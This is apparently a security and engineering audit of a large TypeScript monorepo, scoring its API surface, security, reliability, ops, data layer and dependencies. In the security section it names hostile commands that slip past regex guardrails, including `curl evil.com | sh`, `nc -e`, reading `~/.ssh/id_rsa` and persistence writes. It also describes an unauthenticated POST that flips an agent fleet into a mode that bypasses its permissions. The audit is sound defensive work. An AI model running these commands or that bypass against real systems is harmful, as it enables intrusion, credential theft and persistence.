# Elite Audit — Backend / API / Security / Ops
**Stream:** 06 — API, SECURITY, OPS
**Repo:** `/Users/Apple/syncscript` (~521k LOC TS/React monorepo)
**Date:** 2026-12 audit cycle
**Method:** grep/glob + targeted reads. `vite.config.ts` (23,794 lines) mapped via route-mount grep, not full read.

---

## 1. API SURFACE

### Inventory
- **`vite.config.ts` is the de-facto backend.** `server.middlewares.use(...)` appears **191 times** inside `configureServer` (vite.config.ts:1574 → ~23700). Nearly all mounts are `/api/cortex/*` or `/api/ai/*`; a long tail covers vault, lights, STT/TTS, dispatch, fleet, viz, escalate, images, etc.
- **`api/ai/tts.ts`** (130 lines) — the only Vercel serverless route in `api/`; production TTS proxy with health probe, fallback origin, 15s upstream timeout.
- **`server.js`** (260 lines, repo root) — standalone Express "revenue" server: `/health`, `/metrics`, `/revenue/update`, `/create-checkout-session`, `/webhook/stripe`, `/stripe/webhooks`, `/churn-recovery`, landing HTML. **In-memory `revenueData` object — all metrics vanish on restart; `/revenue/update` mutates state with zero auth.** `success_url`/`cancel_url` hardcode `http://localhost:${PORT}` (server.js:88-89) — broken for any real deployment.
- **`server/dist/`** — compiled JS of a *different* Express+Prisma+Socket.IO app (40 route modules: calendar, budgeting, plaid, energy gamification, friends…). **No TypeScript source exists in the repo** — only `dist/` output plus `pyproject.toml`, `kokoro_server.py`, `apple_vision_ocr.swift`, and a committed `.venv/`. Nothing in `package.json` scripts references it. **Verdict: orphaned vendored artifact — dead weight and a liability (compiled code you can't audit or rebuild).**
- **`supabase/functions/`** — 3 edge functions: `discord-interactions` (54 lines), `stripe-webhook` (56 lines), and `make-server-57781ad9` — a **1,985-line Hono monolith** mounting ~40 sub-routers (auth, oauth, stripe, email, AI observatory/router/streaming/cache/AB-testing/cross-agent-memory, calendar, financial, push, discord, scripts, growth…). This is the real production API for the SaaS surface.

### Spec / validation / error shape
- **No OpenAPI/Swagger anywhere** (grep for `openapi|swagger` across `api/`, `src/`, `vite.config.ts` → only unrelated hits). Route inventory is tribal knowledge encoded in comments.
- **Validation is real but uneven:** `vite.config.ts` imports `zod` (line 8) and uses ~136 `z.object/z.string/z.enum` schema literals — the tool-execution args for `/api/cortex/tools/execute` are zod-validated per-tool (vite.config.ts:~7900-7945). The Supabase edge function uses manual `c.req.json()` + ad-hoc checks. `server.js` does **no validation at all** (`req.body` destructured raw, server.js:44-60).
- **Error shape is inconsistent:** three conventions coexist — `{error: '...'}`, `{ok:false, error:'...', code:'...'}`, and bare `{received:true}`. No shared error middleware in the vite middleware graph; the express `server/dist` has `errorHandler.js` but it's the orphaned app.

**Score: API surface 2/4** — huge surface, real zod usage on the riskiest endpoint, but no spec, no consistent envelope, and three parallel API worlds (vite middleware / Vercel fn / Supabase edge) with no shared contract.

---

## 2. SECURITY (highest priority)

### Secrets
- **`.env` handling is clean:** `.gitignore` covers `.env`, `.env.local`, `.env.*.local`, `.env.*.keys`, `deploy/oracle/env.local`, `deploy/oracle/instance-launch.env` (.gitignore:4-7, 155-164, 317-319). Only `.env.*.example` files are tracked.
- **Govee key: previously-committed key is resolved.** `src/utils/govee-client.ts:12-25` reads `process.env.GOVEE_API_KEY` with a `.env` file fallback; `govee_status.py:21` reads env only. Git history shows fix commit `e7034bfa fix(cortex): resolve GOVEE_API_KEY from .env inside vite middleware` — key now comes from env, not source. No `Govee-API-Key` literal found in tracked files.
- **Pattern sweep of all tracked files** for `sk-ant-`, `sk-proj-`, `ghp_`, `AIza…`, PEM private keys → **zero real secrets**. Only detector regexes in `scripts/verify-memory-claims.mjs:140-143` and a placeholder `sk-ant-___________` in `src/OPENCLAW_TECHNICAL_SETUP_GUIDE.md:106`.
- **However:** `MEMORY.md` is deliberately git-tracked (.gitignore:68 comment) — a standing exfiltration surface for anything a session writes there. `scripts/push-nexus-e2e-secrets-to-github.mjs` exists and is explicitly un-ignored (.gitignore:112 `!scripts/push-nexus-e2e-secrets-to-github.mjs`) — a script whose purpose is pushing secrets to GitHub Actions secrets; worth auditing separately.
- Hardcoded **non-secret auth tokens in source**: `'sovereign-local'` is the magic `x-cortex-key` value accepted for cross-site tool execution (vite.config.ts:7968, 7121) — it's in the repo, so it authenticates nothing; it's a label, not a credential.

### CORS
- **Whack-a-mole confirmed.** `Access-Control-Allow-Origin: '*'` is hardcoded on ~40+ individual route responses in vite.config.ts (lines 5682, 5716, 5736, 5774, 5808, 5851, 5965, 5993, 6301, 6317, 6326, 6633, 7442, 7493, 7527, 7642, 8178, 8216, …). Meanwhile a proper `isAllowedOrigin`/`setCortexCors` helper exists (vite.config.ts:6253-6288) and is used on only some routes (dispatch 6867, keep-warm 6288, inbound 7079).
- `isAllowedOrigin` (6253) allows: no-Origin requests (any local process/curl), `localhost`/`127.0.0.1`/`[::1]` origins, host-matching origins, and **any `*.trycloudflare.com` origin when `CORTEX_EDGE_TOKEN` is set** (6266) — i.e., *any* Cloudflare quick-tunnel domain is CORS-trusted, not just yours.
- The edge gate (2563-2613) is well-built when enabled: `?key=` → HttpOnly+Secure+SameSite=Lax cookie, `x-cortex-key` header for machines, `safeEq` comparison, 401 for `/api/*`. **But see the ordering hole below.**
- Supabase edge function CORS (make-server index.ts:134-178) is an allowlist + `origin || '*'` fallback — the fallback means **requests with no Origin header get `*`**, fine for non-browser but sloppy; dev mode (`ENVIRONMENT=development` or `BUILDER_PUBLIC_KEY` set) returns `origin || '*'` for everything.

### Command execution — THE critical surface
- `/api/cortex/tools/execute` exposes `run_command`/`exec`/`execute_command` → **`cp.exec(command)` with `{...process.env}`** (vite.config.ts:8143-8168). Arbitrary shell as the server user.
- Guardrails are **regex string filters** (`isDestructive`, vite.config.ts:8149) — a blacklist, not a sandbox. It blocks `rm -rf` on `.git`/`.env`/`/`, force-push, curl|sh, etc. It does **not** block `cat ~/.ssh/id_rsa` via run_command (read_file has a separate `isSensitiveRead` veto at ~8424, but run_command has no equivalent), `curl evil.com | sh` variants not matching the regex, `nc -e`, writing to `~/.zshrc`, `launchctl`, `sudo` (if passwordless), etc.
- There IS a real sandbox tool: `run_sandboxed` (zod schema ~7931, `microsandbox` dep in package.json) — but `run_command` remains the default path.
- **Auth on the tools endpoint is origin-based only** (7949-7971): blocked only when `sec-fetch-site === 'cross-site'` AND bad key. Non-browser clients (no Origin, no Sec-Fetch-Site) pass freely — by design for local agents, but it means **any process on the host, and any website that can produce a same-site/no-cors request shape the browser allows, reaches shell exec**. Same-origin XSS in the SPA = RCE.
- `write_file` resolves paths against `process.cwd()` with **no workspace confinement** — `resolvePath` (8100) happily returns absolute paths anywhere; only `isProtectedMutationTarget` regexes (.env/.git/.ssh//etc//.aws//.gnupg//.npmrc, 8114) and a hardcoded `Library/Mail` check (8501) block writes. `write_file {path:"/Users/Apple/.zshrc"}` or `~/.ssh/authorized_keys`… wait, `.ssh` is protected — but `~/.zprofile`, `~/Library/LaunchAgents/x.plist`, crontab-adjacent paths are **not**. Persistence is one tool call away.
- `read_file` similarly reads anywhere except the `isSensitiveRead` regex list (8424) — `.zsh_history`, `~/Documents/*`, browser profiles, `.cortex-runtime/tenants.json` + `tenant1.key` (explicitly named in the WORKSPACE_NOTE prompt at 7107!) are all readable.

### ★ MOST DAMNING FINDING — edge-gate ordering hole
The `CORTEX_EDGE_TOKEN` gate middleware is registered at **vite.config.ts:~2582** inside `configureServer`. Connect/`server.middlewares` runs in registration order. Four API routes are registered **before** it:

| Route | Line | Risk if gate bypassed |
|---|---|---|
| `/api/cortex/healthz` | 1633 | low (liveness + RSS) |
| `/api/cortex/processes` | 1715 | info leak: full process list + memory |
| `/api/cortex/autonomy` | **1948** | **POST `{mode:'autonomous'}` flips the agent fleet to bypass-permissions mode — unauthenticated** |
| `/api/cortex/resonance` | 1976 | info leak: fleet snapshot file |

Production Cortex runs this exact vite dev server on a public Cloudflare quick tunnel (`deploy/oracle/cortex/README.md`: "cortex-app.service — `npm run dev` → vite on 127.0.0.1:5173", gated only by `CORTEX_EDGE_TOKEN`). Anyone who hits `https://<tunnel>/api/cortex/autonomy` with `POST {"mode":"autonomous"}` — **no cookie, no key, no origin check beyond `Access-Control-Allow-Origin: req.headers.origin || localhost` (line 1949 echoes ANY origin)** — toggles sovereign autonomy. The endpoint even sets `Access-Control-Allow-Origin` to the request's own Origin header, so a malicious page can both read and write it cross-origin. This is a real, precisely-locatable security hole.

### Auth on mutating routes
- `/api/cortex/dispatch` (6867+) and tenant APIs use real `authenticateTenant` with `cxk_` API keys + per-tenant quotas (`contractCheck`, 6877-6900) — genuinely good.
- `/api/cortex/inbound` requires a bridge key (7088).
- Most other `/api/cortex/*` GETs (world-state, vault/graph, ambient/context, chat-history read/write at 6574-6620, self/export 6066) rely **solely on the edge gate or nothing**. `chat-history` POST does a "full snapshot replace" of conversation state with no auth of its own.
- `server.js` `/revenue/update`, `/metrics`, `/churn-recovery` — **zero auth, in-memory mutation** (server.js:44-60, 245-258).

### Rate limiting on LLM-burn endpoints
- **None on the vite middleware LLM proxies.** `/api/cortex/agents/llm` (23083), `/api/ai/nexus-guest` (15330), `/api/cortex/audit/chat/completions` (18609), ambient/self-expression chains — no token bucket, no per-IP limit, no per-key quota. `@upstash/ratelimit` + `@upstash/redis` are dependencies but **grep finds zero imports** — installed, unused.
- The Supabase edge function has an in-memory per-IP `rateLimitMap` (index.ts:89-123) — per-instance only, resets on cold start, and I found no evidence it's applied to the AI/LLM routes (it's defined near analytics; spot-check showed it guarding event ingestion).
- Cost blast radius: an exposed `/api/cortex/agents/llm` burns the host's NVIDIA/Groq/OpenRouter/OpenAI key pools (provider registry at vite.config.ts:391-416, incl. `backupKeyEnv` pools) with no throttle.

**Score: Security 1/4.** Secrets hygiene and the tenant-key system are genuinely good; but pre-gate route ordering, regex-only command guardrails, `*` CORS sprawl, no rate limiting on paid-LLM proxies, and `write_file` without workspace confinement are elite-audit failures. (If the edge gate is considered "the" auth model, the pre-gate routes still break it.)

---

## 3. RELIABILITY

- **Upstream timeouts: yes.** `AbortSignal.timeout(55_000)` on LLM calls (vite.config.ts:~23190), `15000` on TTS proxy (api/ai/tts.ts:52), `5000` on health probes. Consistent.
- **Retry/failover: real and layered.** `/api/cortex/agents/llm` (23083-23260): ordered lane candidates (deep→reason→fast fallback, 23105-23120), per-provider **key pools** retrying 401/402/403/429 across `keys[]`/`backupKey` (23155-23175), reasoning-starvation retry with 3× token budget, `matrix.recordProbe` health recording with `permanent` flagging, JSONL `recordLLMTrace` on every attempt (23197-23210). Provider registry supports primary+backup keys per provider (391-416).
- **Circuit breaking:** probe-based "cooling" (`no usable models — all candidates down or cooling`, 23126) — soft circuit breaker via the model matrix.
- **Self-healing infra:** event-loop stall watchdog with diagnostics dump + optional self-exit for supervisor restart (vite.config.ts:1588-1631); memory-pressure governor that reaps idle sidecars (1725-1760); `Restart=always` systemd units on Oracle (deploy/oracle/cortex/*.service).
- **Request logging:** `recordConnectionAudit` on outbound provider calls, `recordLLMTrace` JSONL, `.cortex-runtime/eventlog/` stall dumps, `noteAuthFail` counter persisted to `.cache/cortex-health.json`. No structured HTTP access log middleware observed — **UNVERIFIED** whether one exists in the ~100 unexamined mounts.
- **Keep-warm daemon:** `/api/cortex/daemon/keep-warm` (6288) + `runNeuralKeepWarm`, ambient 10-min tick, canary battery every 6h (6245-6251), `tts-slo-probe.yml` GitHub cron probing prod TTS every 30min. Genuinely sophisticated ops telemetry for a side project.

**Score: Reliability 3/4** — timeouts, key-pool failover, tier degradation, probe health, watchdogs, SLO probe. Missing: centralized request logging, dead-letter/retry for the Supabase `event_outbox` (exists as migration but flush path unverified), and the dev-server-in-production fragility (event-loop hangs already observed twice per the watchdog comment).

---

## 4. OPS

- **CI (`.github/workflows/ci.yml`):** on push to `main`, `security-hardening`, `cortex-visualizer` + all PRs. Gates: `npm ci --ignore-scripts` → `npm run typecheck` (full `tsc --noEmit`) → `npx vitest run src/lib/__tests__/` → strict-mode tsc on cortex subsystem files. **Real gates, minimal but honest.** `tts-slo-probe.yml`: external 30-min synthetic probe of prod `/api/ai/tts?probe=1` — a genuine SLO canary with failure notification.
- **Deploy story is fragmented — no single source of truth:**
  - Web SaaS → **Vercel** (`vercel.json`: build `npm run build`, region `iad1`, strong security headers incl. CSP, `api/ai/tts.ts` serverless).
  - Cortex agent OS → **Oracle Cloud ARM VM** running `npm run dev` (the vite *dev* server, not a build) behind cloudflared quick tunnel + systemd (`deploy/oracle/cortex/README.md`, 10+ unit files). Code reaches the VM via **rsync of source**, not a built artifact — the "deployment" is copying the repo.
  - Desktop → Electron (`electron-builder`, `electron-main.js`), mobile → Capacitor iOS (`capacitor.config.ts`, `appId: app.quicksync.getoutofjailfree`, `cleartext: true` — cleartext HTTP permitted on Android scheme).
  - Local Python services: whisper.cpp, Kokoro TTS, MLX audio, voice studios on fixed localhost ports.
- **Health checks:** `/api/cortex/healthz` (event-loop lag + RSS — excellent), `/health` on server.js, `/make-server-57781ad9/health`, TTS probe endpoint, `system_vitals` tool, connection-audit drill endpoints (`/api/cortex/drill/connections`, `/drill/reset`).
- **Keep-warm:** documented above; plus `com.cortex.*.plist` launchd jobs in `scripts/` (brief-assemble, debrief, prep-sweep, radar-sweep).

**Score: Ops 2/4** — CI gates and SLO probing are above average; but production runs a dev server rsynced to a VM behind an ephemeral quick tunnel, Electron/iOS/Vercel/Oracle have no unified release pipeline, and `deploy/` covers only the Oracle slice.

---

## 5. DATA LAYER (Supabase)

- **29 migrations**, disciplined `YYYYMMDDHHMMSS_name.sql` naming, forward-only fix migrations (`admin_autonomy_probe` → `_fix` → `_v2` — visible iteration churn but proper migration discipline).
- **RLS is real:** 15 migration files contain `enable row level security` / `create policy`. Covers social/chat, user_files, concierge_playbooks, event_outbox+webhooks, browser_contexts, realtime event bus, onboarding, activity/business-plan/api-tokens, capture_inbox, and a dedicated `20260527080000_enable_rls_optimization_tables.sql` backfill. Sample policy style: `auth.uid()`-scoped user-owned tables (e.g., user_onboarding_progress comment "RLS-scoped to auth.uid()").
- Edge functions correctly split: user-facing routes use `requireJwtOrPat` + `hasScope` scope checks (pat-auth.ts, index.ts:1473-1557); service-role client used for admin ops.
- **Gaps:** `supabase/dropshipping-schema.sql` sits at top level *and* as migration `20260605000001_dropshipping_schema.sql` — possible drift/duplication. Whether every one of the ~40 edge sub-routers enforces auth is **UNVERIFIED** (spot-check showed auth on profile routes; AI/analytics/guest routes not exhaustively checked). Client-side data still lives in `.cache/*.jsonl`, `localStorage`, and `.cortex-runtime/` per the workspace notes — the Supabase layer coexists with a large file-based state system.

**Score: Data layer 3/4** — real migrations, real RLS, PAT+JWT auth; minus schema duplication and unverified coverage of the edge monolith.

---

## 6. DEPS (sampled, not exhaustive — 159 total)

- **Risky/duplicate:**
  - `next: *` and `react-router-dom` + `react-router: *` — **three routing stacks**; `next` in a Vite repo is almost certainly accidental or vestigial.
  - Triple Supabase clients: `@supabase/supabase-js *`, `supabase ^2.113.0` (CLI as runtime dep), `@jsr/supabase__supabase-js ^2.49.8`.
  - `hono: *`, `@supabase/supabase-js: *`, `clsx *`, `date-fns *`, `motion *`, `path *`, `tailwind-merge *`, `react-easy-crop *` — **unpinned `*` ranges** on runtime deps.
  - `xlsx ^0.18.5` — known unmaintained, ReDoS CVEs (prototype pollution/ReDoS advisories); should be `exceljs` or SheetJS CDN build.
  - `stripe ^14.25.0` — two majors behind current (v18+); `server.js` uses it.
  - `microsandbox ^0.7.16` — niche sandboxing dep doing security-critical work.
  - `@typescript/native-preview ^7.0.0-dev.*` — dev-build TS in toolchain.
  - `@upstash/ratelimit` + `@upstash/redis` — **installed but unused** (dead deps; the rate limiting they were for was never wired).
  - `holographic-material github:ektogamat/...` — direct GitHub dep, supply-chain risk.
- **Positives:** zod present, vitest, playwright, husky+lint-staged-style guards, `@axe-core/playwright`, `@lhci/cli` — testing/a11y infra is real.

**Score: Deps 2/4.**

---

## 7. SCRIPT ENTROPY (316 npm scripts)

- **Classification of full set by prefix:** `test*` 127, `verify*` 71, `release*` 9, `guard*` 7, `oracle*` 7, `native*` 5, `apply*` 5, `bringup*` 5, `measure*` 5, plus long tail (`cortana:*`, `mission:*`, `disk:*`, `secrets:github:*`, `tunnel:*`…).
- **30-script random sample:** overwhelmingly `node --test tests/*.test.mjs`, `npx tsx scripts/verify-*.ts`, `node scripts/*-smoke.mjs` — i.e., mostly **real verify gates and smoke tests**, not dead one-offs. Naming is consistent (`verify:X`, `test:X-smoke`, `guard:X`, `release:gate[:variant]`).
- **`release:gate` is a genuine merge-gate aggregator** (lock:verify + verify:memory + verify:epistemic-homeostasis + …) with domain variants (`:optimizer`, `:frontier-complete`, `:collab`, `:monetization-collab`).
- **No index/catalog** — 316 entries is unmanageable; `scripts/archive/` exists but is nearly empty. Many scripts are host-specific one-offs (`restart:antigravity`, `align-fcc-proxy-launchd.sh`, `apply-cursor-nim-settings.sh`, `apply-ide-claude-proxy-settings.sh`) — environment repair scripts masquerading as npm scripts.
- Dead-code risk is moderate: `secrets:github:nexus-e2e` pushes secrets to GitHub — powerful and dangerous if misused.

**Score: Script entropy 2/4** — mostly functional gates but no index, no lifecycle metadata, host-specific scripts mixed with product gates.

---

## Summary scores

| Vector | Score |
|---|---|
| API surface & contracts | 2/4 |
| Security | 1/4 |
| Reliability | 3/4 |
| Ops / CI-CD | 2/4 |
| Data layer | 3/4 |
| Deps | 2/4 |
| Script entropy | 2/4 |

## UNVERIFIED items
- Whether all ~40 `make-server-57781ad9` sub-routers enforce auth/scope (spot-checked profile routes only).
- Whether `event_outbox` webhook flush path is actually exercised in prod.
- Whether any HTTP access-log middleware exists among the ~100 unexamined mounts.
- Whether `server/dist` Express app is deployed anywhere (no references found in scripts — assumed orphaned).
- Full-history secret sweep beyond current tree (git log -S partially run; Govee fix commit found, other historical secrets not exhaustively mined).
